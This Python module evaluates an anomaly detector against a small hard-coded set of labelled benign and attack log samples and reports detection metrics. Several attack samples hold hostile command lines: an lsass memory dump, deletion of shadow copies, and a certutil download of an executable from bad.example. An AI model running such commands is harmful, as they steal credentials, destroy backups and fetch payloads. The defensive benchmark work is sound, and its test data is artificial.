from __future__ import annotations

import json
import uuid
from typing import Any

from app.db import record_audit, utc_now
from app.engine.ml_detector import AnomalyDetector, get_anomaly_detector

BENCHMARK_SAMPLES: list[dict[str, Any]] = [
    # --- BENIGN BASELINE TELEMETRY (label=0) ---
    {"label": 0, "ioc_hits": 0, "log": {"event_type": "user.session.start", "user": "alice@acme-corp.io", "failed_attempts": 0, "geo_distance_km": 12, "bytes_out": 2048}},
    {"label": 0, "ioc_hits": 0, "log": {"EventID": 4624, "host": "WS-01", "user": "bob", "failed_attempts": 1, "geo_distance_km": 0, "bytes_out": 4096}},
    {"label": 0, "ioc_hits": 0, "log": {"event_type": "dns_query", "host": "WS-02", "domain": "api.github.com", "beacon_jitter_pct": 48.5, "bytes_out": 1200}},
    {"label": 0, "ioc_hits": 0, "log": {"event_type": "s3_read", "user": "deploy-bot", "objects_downloaded": 4, "bytes_out": 6144}},
    {"label": 0, "ioc_hits": 0, "log": {"EventID": 4688, "host": "DEV-09", "process": "git.exe status", "failed_attempts": 0}},
    {"label": 0, "ioc_hits": 0, "log": {"event_type": "user.authentication.sso", "user": "carol@acme-corp.io", "failed_attempts": 2, "geo_distance_km": 85}},
    {"label": 0, "ioc_hits": 0, "log": {"event_type": "agent_heartbeat", "host": "LNX-WEB-01", "bytes_out": 512}},
    {"label": 0, "ioc_hits": 0, "log": {"event_type": "health_probe", "host": "APP-03", "objects_downloaded": 1, "beacon_jitter_pct": 35.0}},
    {"label": 0, "ioc_hits": 0, "log": {"EventID": 4624, "host": "WS-11", "user": "dave", "failed_attempts": 0, "geo_distance_km": 40}},
    {"label": 0, "ioc_hits": 0, "log": {"event_type": "cdn_sync", "host": "BLD-01", "bytes_out": 3072, "beacon_jitter_pct": 62.0}},
    # --- ATTACK / ANOMALY TELEMETRY (label=1) ---
    {"label": 1, "ioc_hits": 1, "log": {"event_type": "user.authentication.auth_via_mfa_spray", "user": "elena@acme-corp.io", "failed_attempts": 48, "src_ip": "185.220.101.47"}},
    {"label": 1, "ioc_hits": 0, "log": {"event_type": "user.session.start", "geo_distance_km": 9140, "impossible_travel": True}},
    {"label": 1, "ioc_hits": 0, "log": {"EventID": 4688, "ParentImage": "winword.exe", "CommandLine": "powershell.exe -enc SQBFAFgA..."}},
    {"label": 1, "ioc_hits": 0, "log": {"EventID": 10, "process": "procdump.exe -ma lsass.exe"}},
    {"label": 1, "ioc_hits": 0, "log": {"EventID": 4688, "CommandLine": "vssadmin.exe delete shadows /all /quiet"}},
    {"label": 1, "ioc_hits": 0, "log": {"eventName": "AttachUserPolicy", "policy": "AdministratorAccess", "iam_user": "ci-bot"}},
    {"label": 1, "ioc_hits": 0, "log": {"eventName": "GetObject", "objects_downloaded": 650, "bytes_out": 180000000}},
    {"label": 1, "ioc_hits": 1, "log": {"event_type": "dns_beacon", "domain": "cdn-telemetry-sync.xyz", "beacon_jitter_pct": 1.8}},
    {"label": 1, "ioc_hits": 0, "log": {"EventID": 4625, "host": "DC-01", "message": "4625 failed logon burst"}},
    {"label": 1, "ioc_hits": 0, "log": {"EventID": 4104, "CommandLine": "certutil -urlcache -split -f http://bad.example/a.exe"}},
    {"label": 1, "ioc_hits": 0, "log": {"event_type": "package_postinstall_exec", "package": "auth-helper-utils@2.4.1", "command": "postinstall exfil .env"}},
    {"label": 1, "ioc_hits": 0, "log": {"EventID": 4697, "host": "FIN-SRV-02", "message": "Suspicious service installed via psexec"}},
]


def _roc_auc(y_true: list[int], y_scores: list[float]) -> float:
    pos = [s for y, s in zip(y_true, y_scores) if y == 1]
    neg = [s for y, s in zip(y_true, y_scores) if y == 0]
    if not pos or not neg:
        return 0.0
    wins = 0.0
    for p in pos:
        for n in neg:
            if p > n:
                wins += 1.0
            elif p == n:
                wins += 0.5
    return round(wins / (len(pos) * len(neg)), 4)


def _pr_auc(y_true: list[int], y_scores: list[float]) -> float:
    total_pos = sum(y_true)
    if total_pos == 0:
        return 0.0
    paired = sorted(zip(y_scores, y_true), key=lambda x: x[0], reverse=True)
    tp = 0
    fp = 0
    precisions: list[float] = []
    recalls: list[float] = []
    for _score, y in paired:
        if y == 1:
            tp += 1
        else:
            fp += 1
        precisions.append(tp / (tp + fp))
        recalls.append(tp / total_pos)
    auc = 0.0
    prev_r = 0.0
    for p, r in zip(precisions, recalls):
        auc += p * (r - prev_r)
        prev_r = r
    return round(auc, 4)


def evaluate_detector(detector: AnomalyDetector | None = None, threshold: float | None = None) -> dict[str, Any]:
    det = detector or get_anomaly_detector()
    thresh = float(threshold if threshold is not None else det.threshold)

    y_true: list[int] = []
    y_scores: list[float] = []
    tp = fp = tn = fn = 0

    for item in BENCHMARK_SAMPLES:
        res = det.score(item["log"], ioc_match_count=int(item.get("ioc_hits", 0)))
        sc = float(res["ml_anomaly_score"])
        pred = 1 if sc >= thresh else 0
        lbl = int(item["label"])
        y_true.append(lbl)
        y_scores.append(sc)
        if pred == 1 and lbl == 1:
            tp += 1
        elif pred == 1 and lbl == 0:
            fp += 1
        elif pred == 0 and lbl == 0:
            tn += 1
        else:
            fn += 1

    precision = round(tp / max(1, tp + fp), 4)
    recall = round(tp / max(1, tp + fn), 4)
    f1 = round((2 * precision * recall) / max(1e-9, precision + recall), 4) if (precision + recall) > 0 else 0.0
    fpr = round(fp / max(1, fp + tn), 4)

    sweep = {}
    for th in (45.0, 55.0, 60.0, 70.0):
        s_tp = sum(1 for y, s in zip(y_true, y_scores) if y == 1 and s >= th)
        s_fp = sum(1 for y, s in zip(y_true, y_scores) if y == 0 and s >= th)
        s_fn = sum(1 for y, s in zip(y_true, y_scores) if y == 1 and s < th)
        s_tn = sum(1 for y, s in zip(y_true, y_scores) if y == 0 and s < th)
        sweep[str(int(th))] = {
            "precision": round(s_tp / max(1, s_tp + s_fp), 4),
            "recall": round(s_tp / max(1, s_tp + s_fn), 4),
            "fpr": round(s_fp / max(1, s_fp + s_tn), 4),
        }

    return {
        "model_version": det.model_version,
        "dataset_size": len(BENCHMARK_SAMPLES),
        "threshold": thresh,
        "confusion_matrix": {"tp": tp, "fp": fp, "tn": tn, "fn": fn},
        "precision": precision,
        "recall": recall,
        "f1_score": f1,
        "fpr": fpr,
        "roc_auc": _roc_auc(y_true, y_scores),
        "pr_auc": _pr_auc(y_true, y_scores),
        "threshold_sweep": sweep,
    }


def evaluate_and_record(conn: Any, actor: str = "MLEvaluator", threshold: float | None = None) -> dict[str, Any]:
    report = evaluate_detector(threshold=threshold)
    eval_id = f"MLE-{uuid.uuid4().hex[:8].upper()}"
    now = utc_now()
    conn.execute(
        """
        INSERT INTO ml_evaluations (
            id, model_version, dataset_size, precision_score, recall_score, f1_score,
            roc_auc, pr_auc, fpr, threshold, notes, evaluated_at
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        """,
        (
            eval_id,
            report["model_version"],
            report["dataset_size"],
            report["precision"],
            report["recall"],
            report["f1_score"],
            report["roc_auc"],
            report["pr_auc"],
            report["fpr"],
            report["threshold"],
            json.dumps(report["confusion_matrix"]),
            now,
        ),
    )
    record_audit(conn, actor, "ML_EVALUATION_RUN", eval_id, f"f1={report['f1_score']}, fpr={report['fpr']}, roc_auc={report['roc_auc']}")
    report["evaluation_id"] = eval_id
    report["evaluated_at"] = now
    return report


if __name__ == "__main__":
    print(json.dumps(evaluate_detector(), indent=2))
